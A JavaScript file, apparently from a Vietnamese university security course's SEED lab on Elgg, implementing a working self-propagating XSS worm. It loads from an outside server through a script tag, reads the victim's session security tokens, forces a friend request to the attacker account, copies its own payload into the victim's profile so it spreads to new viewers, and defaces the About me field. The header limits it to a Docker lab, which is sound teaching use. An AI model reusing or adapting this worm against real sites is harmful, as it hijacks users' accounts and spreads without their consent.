/*
 * worm.js — Self-Propagation XSS Worm (Link approach)
 * Đề tài: 06. XSS — Nhóm 6, An toàn máy tính (CompSec K68A4)
 *
 * CÁCH HOẠT ĐỘNG (chỉ trong môi trường lab Docker Elgg):
 *  1. Payload trong Brief Description của nạn nhân có thẻ:
 *     <script src="http://localhost:8000/worm.js"></script>
 *  2. Khi nạn nhân mở hồ sơ chứa payload, trình duyệt nạn nhân tự tải
 *     file worm.js từ web server bên ngoài (localhost:8000) và thực thi
 *     trong phiên đăng nhập của nạn nhân.
 *  3. Worm thực hiện 3 hành động dưới phiên nạn nhân:
 *     a. Kết bạn với tài khoản tấn công (samy, GUID 59)
 *     b. Ghi lại đúng payload ban đầu vào Brief Description của nạn nhân
 *        -> hồ sơ nạn nhân trở thành điểm phát tán mới (tự lan truyền)
 *     c. Đổi About me thành: "Tài khoản này đã bị Hack bởi 23001913"
 *
 * LƯU Ý ĐẠO ĐỨC: file này chỉ phục vụ bài lab SEED trên môi trường
 * Docker tự dựng. Cấm chạy vào bất kỳ hệ thống thật nào.
 */

(function () {
  "use strict";

  // Mỗi trang chỉ cho phép worm chạy 1 lần (tránh 2 POST đua nhau làm hỏng dữ liệu)
  if (window.__wormRan) return;
  window.__wormRan = true;

  // ==== THÔNG SỐ NHÓM 6 ====
  var ATTACKER_GUID = 59;        // GUID của samy (xác minh bằng profile URL)
  var MSV = "23001913";          // Mã sinh viên của thành viên thực hiện
  var WORM_URL = "http://localhost:8000/worm.js";

  // Payload <= 250 ký tự đặt trong Brief Description của nạn nhân
  var PAYLOAD = '<script src="' + WORM_URL + '"></script>';
  var HACK_MSG = "Tài khoản này đã bị Hack bởi " + MSV;

  // ==== PHẦN TẤN CÔNG — chạy khi elgg đã sẵn sàng ====
  function attack() {
    var user = elgg.session.user;
    var sec = elgg.security.token;
    if (!user || !sec) return;

    if (user.guid == ATTACKER_GUID) return;        // Không tự tấn công samy

    // Site URL theo trang đang mở (đảm bảo cùng origin -> kèm cookie phiên)
    var SITE = (typeof elgg.getSiteUrl === "function") ? elgg.getSiteUrl() : (window.location.origin + "/");

    var guid = user.guid;
    var name = user.name;
    var ts = sec.__elgg_ts;
    var token = sec.__elgg_token;

  // ==== (a) KẾT BẠN NGOÀI Ý MUỐN ====
  // GET /action/friends/add?friend=<samy>&__elgg_ts=..&__elgg_token=..
  var addFriend = new Image();
  addFriend.src = SITE + "action/friends/add?friend=" + ATTACKER_GUID +
                  "&__elgg_ts=" + ts + "&__elgg_token=" + token;

  // ==== (b) + (c) SỬA HỒ SƠ NẠN NHÂN ====
  // POST /action/profile/edit với 2 trường:
  //   briefdescription = PAYLOAD  (điểm lan truyền mới)
  //   description      = HACK_MSG (About me — bằng chứng kết quả)
  var data =
      "briefdescription=" + encodeURIComponent(PAYLOAD) +
      "&accesslevel%5Bbriefdescription%5D=2" +
      "&description=" + encodeURIComponent(HACK_MSG) +
      "&accesslevel%5Bdescription%5D=2" +
      "&name=" + encodeURIComponent(name) +
      "&guid=" + guid +
      "&__elgg_ts=" + ts + "&__elgg_token=" + token;

  var xhr = new XMLHttpRequest();
  xhr.open("POST", SITE + "action/profile/edit", true);
  xhr.setRequestHeader("Content-type", "application/x-www-form-urlencoded");
  xhr.send(data);
  }

  // ==== CHỜ ELGG SẴN SÀNG ====
  // Payload nằm giữa trang, còn elgg.js nằm cuối trang — nên khi worm.js
  // thực thi, elgg thường CHƯA được nạp. Phải chờ nó có mặt rồi mới tấn công.
  function ready() {
    return (typeof elgg !== "undefined") && elgg.session && elgg.session.user &&
           elgg.security && elgg.security.token;
  }

  if (ready()) {
    attack();
  } else {
    var timer = setInterval(function () {
      if (ready()) { clearInterval(timer); attack(); }
    }, 50);
    setTimeout(function () { clearInterval(timer); }, 10000); // bỏ sau 10s
  }
})();
